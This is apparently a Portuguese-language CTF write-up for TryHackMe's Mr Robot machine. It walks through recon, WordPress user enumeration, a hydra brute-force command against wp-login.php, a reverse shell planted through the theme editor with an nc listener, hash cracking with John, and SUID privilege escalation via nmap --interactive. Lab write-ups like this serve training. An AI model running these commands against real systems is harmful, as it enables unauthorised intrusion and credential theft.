# Mr-Robot-CTF---TryHackMe
# 🕵️‍♂️ Mr Robot CTF — TryHackMe

<p align="center">
  <img src="https://img.shields.io/badge/Platform-TryHackMe-red?style=for-the-badge"/>
  <img src="https://img.shields.io/badge/Focus-Web%20Pentest-blue?style=for-the-badge"/>
  <img src="https://img.shields.io/badge/Difficulty-Beginner%20%2F%20Intermediate-green?style=for-the-badge"/>
</p>

---

## 📌 Sobre

Este repositório documenta minha abordagem para a máquina **Mr Robot CTF** da TryHackMe, focando em técnicas práticas de pentest.

> ⚠️ Este writeup NÃO contém flags, credenciais ou respostas diretas, respeitando as regras da plataforma.

---

## 🎯 Objetivo

Explorar uma aplicação web baseada em WordPress e:

* Identificar vulnerabilidades
* Obter acesso inicial
* Executar código remotamente
* Escalar privilégios até root

---

## 🧠 Metodologia

### 🔍 1. Reconhecimento

Identificação inicial do alvo e análise da superfície de ataque:

```bash
nmap -sC -sV <IP>
```

Exploração manual no navegador:

```bash
http://<IP>
http://<IP>/robots.txt
```

---

### 🧪 2. Enumeração

Descoberta de diretórios e endpoints:

```bash
gobuster dir -u http://<IP> -w /usr/share/wordlists/dirb/common.txt
```

Identificação de CMS (WordPress):

```bash
http://<IP>/wp-login.php
```

Enumeração de usuários:

```bash
wpscan --url http://<IP> -e u
```

---

### 🔐 3. Ataque de Autenticação

Testes manuais:

* Diferença entre usuário inválido e senha incorreta

Brute force com wordlist:

```bash
hydra -l <usuario> -P wordlist.txt <IP> http-post-form "/wp-login.php:log=^USER^&pwd=^PASS^:F=incorrect"
```

Otimização da wordlist:

```bash
sort wordlist.txt | uniq > clean.txt
```

---

### 💻 4. Acesso ao Painel

Após autenticação:

* Navegação pelo painel WordPress
* Identificação de funcionalidades exploráveis

---

### 🐚 5. Execução Remota (RCE)

Exploração via editor de tema:

* Modificação de arquivos PHP
* Inserção de payload de reverse shell

Listener:

```bash
nc -lvnp 4444
```

Disparo:

```bash
http://<IP>/pagina-inexistente
```

---

### 🔁 6. Pós-exploração

Enumeração básica do sistema:

```bash
whoami
id
pwd
ls
```

Exploração de diretórios:

```bash
cd /home
ls
```

Busca por arquivos interessantes:

```bash
find / -name "*.txt" 2>/dev/null
```

---

### 🔐 7. Cracking de Hash

Identificação de hash:

```bash
cat arquivo_hash
```

Cracking com John:

```bash
john hash.txt --format=raw-md5 --wordlist=wordlist.txt
```

---

### 🚀 8. Escalada de Privilégio

Enumeração de binários SUID:

```bash
find / -perm -4000 2>/dev/null
```

Testes com binários potencialmente exploráveis:

```bash
nmap --interactive
```

---

## 🧰 Ferramentas Utilizadas

* Nmap
* Gobuster
* WPScan
* Hydra
* John the Ripper
* Netcat
* Linux CLI

---

## 🧠 Lições Aprendidas

* Enumeração é a fase mais crítica
* WordPress pode vazar informações sensíveis
* Otimização de wordlists melhora desempenho
* RCE via painel administrativo é uma falha real
* Hash cracking nem sempre depende de brute force
* SUID mal configurado pode levar a root

---

## 🏁 Fluxo do Ataque

```text
Recon → Enumeração → Acesso → RCE → Pós-exploração → Escalada → Root
```

---

## 📌 Observações

Este projeto tem fins educacionais e demonstra técnicas comuns em testes de invasão controlados.

---

## 👨‍💻 Autor

**Mateus Papaes**
